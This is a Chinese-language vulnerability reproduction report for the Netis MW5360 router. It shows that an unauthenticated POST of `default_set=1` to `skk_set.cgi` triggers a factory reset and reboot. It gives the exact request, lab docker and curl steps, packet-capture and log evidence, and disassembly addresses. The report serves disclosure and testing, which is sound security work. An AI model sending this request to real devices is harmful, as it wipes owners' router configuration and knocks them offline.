# VULN-mw5360-28-unauth-factory-reset —— Netis MW5360 V1.0.1.7563 未授权恢复出厂设置/重启（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的 `skk_set`（0x419790）→ `loop_set`（0x4193b4）表项 63
  `default_set`（0x414edc）在**未认证**请求下直接执行厂商的恢复出厂命令：

  ```
  system("flash reset")        # 0x414efc, 0x427a0c = "flash reset"
  return 0x7f
  ```

  `/bin/flash` 自带用法说明：`reset -- reset current setting to default`。
  `skk_set` 收到返回值 0x7f 后进入特殊分支（0x419878..0x4198a8）：

  ```
  apmib_update(4)              # 把 MIB 写回 flash
  USB_Device_Down()
  RunSystemCmd("reboot")       # 0x428384 = "reboot"
  ```

  整条路径不检查会话 —— `skk_set.cgi` 在 `IGD_CGI_FUN_MAP`（0x43a8c0）里 flags=1，
  `IGD_GetCgiHandler`（0x407900）在该镜像默认 MIB 下放行（不发送任何 Cookie 即通过）。
  只要请求里带一个名字为 `default_set` 的字段，就能让设备**恢复出厂设置并重启**。
  **CWE-306**（Missing Authentication for Critical Function）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，body `default_set=1`。
- 证据：
  - `evidence/VULN-mw5360-28-unauth-factory-reset.pcap` —— 56 帧真实抓包，
    sha256 `cd67e8ea74721f4f52f92c65fa8a8ea01ea2c04463b24e762e896e3c63fda33c`，
    本次运行 nonce `RV-164594684dd5e89d2d7e0030`（PCAP 原始字节里出现 3 次）
  - `poc/vuln-mw5360-28-unauth-factory-reset.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **9.1 (Critical)**
  （网络可达、无需认证；恢复出厂设置擦除设备配置（I:H）并重启（A:H））

## 2. 前置条件与边界

- **无需认证**：PoC 全程不带 Cookie；请求前用 `skk_get.cgi?...app=routerState` 确认
  `login_flag=0`。`skk_set.cgi` 的 flags=1 在该镜像默认 MIB 下被放行（同 VULN-01 的边界）。
- **无需非默认配置**：容器出厂状态即可。
- **触发字段**：只要表单里有名为 `default_set` 的字段（值任意，非空即被 `get_form_value` 取到）
  就会命中 setter 表第 63 项。`loop_set` 调 `default_set` 的 f1（0x414edc）：
  内部 `system("flash reset")` 后返回 0x7f；`loop_set` 因 f1 返回非 0 立即把 0x7f 送回
  `skk_set`，`skk_set` 走 0x7f 分支（`apmib_update(4)` → `USB_Device_Down` →
  `RunSystemCmd("reboot")`）。
- **lab 限制（如实）**：容器里没有 MTD/flash 设备，`/bin/flash reset` 启动后立刻
  `qemu: uncaught target signal 10 (Bus error)` 退出（日志里这一行是「flash 真的被启动」的直接证据）。
  因此「配置被擦除」这一步在 lab 里观察不到 —— 该效果依据厂商 `/bin/flash` 的 usage 文案
  （`reset -- reset current setting to default`）和静态调用点；lab 里能完整观察到的是：
  handler 命中并返回 0x7f、`flash reset` 被 system() 启动、`skk_set` 的 0x7f 分支执行
  （`killall: usb_inet` 等 libapmib 输出）。真机上同一路径就是恢复出厂 + 重启。
- **与已有条目的关系**：VULN-mw5360-11（未认证 `passwd_set` 改管理员口令）同样是 `skk_set`
  的未授权关键操作，本条是另一个表项/另一条路径（`default_set` 表项 63，
  `system("flash reset")` + 0x7f 重启分支），根因是「关键管理功能缺少认证」（CWE-306），
  并非 VULN-01..04 的 shell 拼接注入（这里命令是固定字符串，没有任何用户输入拼进 shell）。
- 未验证：真机上的实际擦除/重启效果、认证态下是否仍可触发（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`；命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs；`/bin/netis.cgi` 为保留 argv[0] 的 host wrapper，实际执行未改动的
  vendor `/bin/netis.cgi.mips`，MIPS32-LE / uClibc，qemu-mipsel-static）
- 容器启动：`docker run -itdP --name mw5360_inj2_4 <镜像>`，
  `docker port mw5360_inj2_4 80/tcp` 得宿主端口 56456
- 容器内观测（lab 特有）：本镜像只 `EXPOSE 80/tcp`，因此 PoC 用
  `docker exec <容器> /hostbin/busybox sh -c "grep -F -c -e '<模式>' /var/log/boa.log"`
  读取 boa 的 CGI 日志确认 handler 命中 / 返回值 / flash 启动 / 重启分支；
  该步骤只用于 lab 观测，真实设备上对应的是串口/系统日志。

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# macOS 垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 全新容器（基线要求：boa.log 里没有 default_set 的 marker / ret=127 行）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_inj2_4 "$IMG"
PORT=$(docker port mw5360_inj2_4 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200：
curl -s --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:$PORT/login.html

# 2) 手动跑 PoC（可选）
python3 poc/vuln-mw5360-28-unauth-factory-reset.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（写入 MANIFEST 即为 PASS）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-28-unauth-factory-reset.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-28-unauth-factory-reset \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-28-unauth-factory-reset.pcap`，56 帧，25244 字节
- sha256：`cd67e8ea74721f4f52f92c65fa8a8ea01ea2c04463b24e762e896e3c63fda33c`
- 本次运行 nonce：`RV-164594684dd5e89d2d7e0030`（`X-Repro-Nonce` 请求头，PCAP 原始字节里
  出现 3 次，repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56456,http -Y http`，全部发往 127.0.0.1:56456）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?...app=routerState` → frame 25: 200（`login_flag=0`）
  - frame 34: `POST /cgi-bin/skk_set.cgi`（对照，Content-Length 31，body
    `717569636b5f7365743d3126646f6d61696e4e616d653d6e657469732e6363` =
    `quick_set=1&domainName=netis.cc`）→ frame 39: 200，body `["SUCCESS"]`
  - frame 48: `POST /cgi-bin/skk_set.cgi`（触发，Content-Length 13，body
    `64656661756c745f7365743d31` = `default_set=1`）→ frame 52: 200，**body 为空**

### 5.2 关键日志

触发请求后容器 `/var/log/boa.log` 新增（PoC 读到并以此判定）：

```
 19:06:57 ----------[default_set=1]-----------
qemu: uncaught target signal 10 (Bus error) - core dumped
 19:06:57 [loop_set,3359] ret=127, MAP[63].name=default_set
killall: usb_inet: no process killed
ifconfig: ioctl 0x8913 failed: No such device
/bin/sh: can't create /proc/reset_lte: nonexistent directory
```

- `----------[default_set=1]-----------`：loop_set 命中表项 63，进入 default_set；
- `uncaught target signal 10 (Bus error)`：`system("flash reset")` 真的把 `/bin/flash` 启动了
  （容器无 MTD 设备 → 厂商 flash 程序访问 flash 时 SIGBUS；真机上这一步就是擦除配置）；
- `ret=127, MAP[63].name=default_set`：default_set 返回 0x7f（=127），loop_set 把它回给 skk_set；
- `killall: usb_inet ...` / `ifconfig ...` / `/proc/reset_lte`：`skk_set` 的 0x7f 分支
  （apmib_update(4) → USB_Device_Down → RunSystemCmd("reboot")）里 libapmib 的输出。

对照请求 `quick_set=1&domainName=netis.cc` 之后日志只多了
`----------[quick_set=1]-----------` 与 quick_set 自身的脚本输出，**没有**上述任何一行；
`ret=127` 行也不出现（quick_set 走正常返回 0）。

PoC 在本次抓包 run 上的输出：

```
[PASS] baseline: no default_set/ret=127 marker in log yet: marker=0 ret127=0 flash_bus=0
[PASS] unauthenticated: routerState login_flag=0 (no Cookie sent): HTTP 200 login_flag=0
[PASS] control: benign quick_set=1&domainName=netis.cc -> SUCCESS, no default_set/reset lines: HTTP 200 body='["SUCCESS"]' marker 0->0 ret127 0->0
trigger: POST /cgi-bin/skk_set.cgi default_set=1 -> HTTP 200 body=''
[PASS] trigger: default_set handler ran (log marker + ret=127 = factory-reset value 0x7f): marker 0->1 ret127 0->1
[PASS] trigger: /bin/flash launched (SIGBUS in lab, no MTD) -> factory-reset command ran: flash_bus 0->1
[PASS] trigger: skk_set 0x7f branch executed (libapmib usb_inet/reboot lines): usb_inet 0->1
REPRO_VERDICT: PASS ...
```

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）

- setter 表 0x43b2a0（20 字节表项）第 63 项：`name="default_set"`，f1=0x414edc，其余为 0。
- `default_set`（0x414edc）：`0x414efc CALL system`，参数 0x427a0c = `"flash reset"`；
  `0x414f04 addiu $t8,$zero,0x7f`，返回 0x7f。
- `skk_set`（0x419790）在 loop_set 返回后比较 0x7f：
  `0x4197f8..0x419800 beq $t8,0x7f,0x419878` → 0x419878 起：
  `apmib_update(4)`（0x41987c）、`USB_Device_Down`（0x419884）、
  `RunSystemCmd(0x428384="reboot")`（0x4198a8，日志标记 skk_set.c / skk_set / 行 0xd62）。
- `/bin/flash`（厂商 MIPS 二进制）字符串含
  `Usage: flash cmd` / `option:` / `default -- write all flash parameters from hard code.` /
  `reset -- reset current setting to default.`
- `libapmib.so` 内含 `usb_inet`、`reset_lte` 字符串，对应 0x7f 分支里 USB_Device_Down 等
  libapmib 调用的日志输出。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 读 boa.log | 无 default_set marker / ret=127 / SIGBUS | 0 / 0 / 0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `quick_set=1&domainName=netis.cc` | `["SUCCESS"]`，无 default_set/reset 行 | `["SUCCESS"]`，计数不变 |
| 触发 | `default_set=1` | HTTP 200 空 body；日志出现 default_set marker 且 ret=127 | 200 空 body；marker 0→1，ret127 0→1 |
| 触发证据 | 日志 | flash 被启动：SIGBUS 行 | flash_bus 0→1 |
| 触发证据 | 日志 | 0x7f 分支：usb_inet 行 | usb_inet 0→1 |

判定：同时满足「对照不触发 + 触发后日志出现 default_set 的 ret=127 + flash 被启动 +
0x7f 重启分支行 + PCAP 含本次 nonce」→ PASS（`repro-verify.sh` 严格判读）。

## 7. 没测 / 未成功的部分（如实边界）

- **真机实际擦除效果未测**：lab 无 MTD，`/bin/flash reset` 直接 SIGBUS，观察不到配置被擦；
  「恢复出厂设置」的依据是厂商 `/bin/flash` 的 usage（reset = reset current setting to default）
  与 `system("flash reset")` 调用点。容器里能证实的是 handler 命中、flash 被启动、0x7f 分支执行。
- **重启效果未观测**：`RunSystemCmd("reboot")` 在容器里被 system() 执行（busybox reboot 在
  容器里无副作用、返回 0），容器仍在运行；真机的重启未测。
- **认证态未测**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 `skk_set.cgi`
  是否仍免登录未验证。
- **其它表项未枚举**：本轮只验证 `default_set`（工厂复位）+ 其 0x7f 重启分支；
  `reboot_set`（0x414d8c，AT+CFUN=15）走 `lte_putAtCmdQueue`，在 lab 队列等待循环里阻塞
  不返回，未作为本条证据。
- **是否影响持久化配置**：未验证 `apmib_update(4)` 在本 lab 中是否改写了什么文件。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-11-unauth-passwd-change.md`（同 `skk_set` 家族的
  未授权口令改写）、`REPORT-VULN-mw5360-33-unauth-backup-admin-password.md`（未授权备份下载）、
  `REPORT-VULN-mw5360-27-cmdinj-quickset-domainname.md`（同 `skk_set` 家族的 quick_set 命令注入）
